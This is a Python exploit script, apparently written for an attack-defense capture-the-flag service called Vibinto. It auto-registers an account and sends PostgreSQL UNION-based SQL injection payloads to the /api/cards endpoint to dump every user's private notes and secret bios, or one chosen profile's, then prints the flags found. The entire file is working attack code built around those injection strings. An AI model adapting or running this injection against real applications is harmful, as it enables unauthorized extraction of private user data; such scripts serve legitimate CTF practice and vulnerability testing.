#!/usr/bin/env python3
"""Vibinto SQL injection exploit: dump private notes and secret bios by UNION.

The exploit registers an ordinary account (or uses --login/--password), then
sends a UNION payload to /api/cards/{id}. By default it aggregates every
profile's `note` and `secret_bio` in one row and prints all flags. With
--target-id it extracts one profile's fields separately.

Examples:
  VIBINTO_PORT=8080 python3 sploits/sqli.py HOST
  VIBINTO_PORT=8080 python3 sploits/sqli.py HOST --target-id 7
  VIBINTO_PORT=8080 python3 sploits/sqli.py HOST --login my_login --password my_password
"""

import json
import os
import re
import secrets
import sys
import urllib.parse

import requests

try:
    from faker import Faker
    fake = Faker()
except ImportError:
    fake = None

HOST = "127.0.0.1"
PORT = int(os.environ.get("VIBINTO_PORT", "8080"))
BASE = f"http://{HOST}:{PORT}"
FLAG_PATTERN = r"[a-zA-Z]{31}="
TIMEOUT = 5


def creds():
    if fake is not None:
        base = re.sub(r"[^A-Za-z0-9_$]", "_", fake.user_name())
        password = fake.password(length=24, special_chars=False)
    else:
        base = "exploit"
        password = secrets.token_urlsafe(24)
    return (base[:40] or "exploit") + "_" + secrets.token_hex(3), password


def register_and_login(session):
    for _ in range(5):
        login, password = creds()
        response = session.post(
            f"{BASE}/api/register",
            json={"login": login, "password": password},
            timeout=TIMEOUT,
        )
        if response.status_code == 409:
            continue
        if response.status_code != 201:
            raise RuntimeError(f"register failed: HTTP {response.status_code}")
        response = session.post(
            f"{BASE}/api/login",
            json={"login": login, "password": password},
            timeout=TIMEOUT,
        )
        if response.status_code == 200:
            return
        raise RuntimeError(f"login failed: HTTP {response.status_code}")
    raise RuntimeError("could not register a unique account")


def login_existing(session, login, password):
    response = session.post(
        f"{BASE}/api/login",
        json={"login": login, "password": password},
        timeout=TIMEOUT,
    )
    if response.status_code != 200:
        raise RuntimeError(f"login failed: HTTP {response.status_code}")


def run_union(session, payload):
    path = "/api/cards/" + urllib.parse.quote(payload, safe="")
    response = session.get(f"{BASE}{path}", timeout=TIMEOUT)
    if response.status_code != 200:
        raise RuntimeError(f"UNION failed: HTTP {response.status_code}")
    return response.json().get("description") or ""


def dump_all(session):
    payload = ("-1 UNION ALL SELECT 0::bigint,'notes','Notes',18::smallint,"
               "coalesce(string_agg(note||'|'||secret_bio,E'\\n'),''),"
               "1::smallint FROM profiles--")
    return run_union(session, payload)


def dump_target(session, target_id):
    result = []
    for field in ("note", "secret_bio"):
        payload = ("-1 UNION ALL SELECT u.id,u.login,p.display_name,p.age,p.%s,p.photo_id "
                   "FROM users u JOIN profiles p ON p.user_id=u.id WHERE u.id=%d--"
                   % (field, target_id))
        result.append(run_union(session, payload))
    return "\n".join(result)


def main():
    global HOST, BASE
    import argparse

    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", nargs="?", default=HOST)
    parser.add_argument("--target-id", type=int, help="extract one profile instead of dumping all")
    parser.add_argument("--login", help="existing ordinary account login")
    parser.add_argument("--password", help="existing ordinary account password")
    args = parser.parse_args()

    HOST, BASE = args.host, f"http://{args.host}:{PORT}"

    session = requests.Session()
    if args.login and args.password:
        login_existing(session, args.login, args.password)
    else:
        register_and_login(session)

    if args.target_id is not None:
        text = dump_target(session, args.target_id)
    else:
        text = dump_all(session)
    for flag in sorted(set(re.findall(FLAG_PATTERN, text))):
        print(flag, flush=True)


if __name__ == "__main__":
    try:
        main()
    except Exception as error:
        print(f"sqli exploit failed: {error}", file=sys.stderr)
        sys.exit(1)
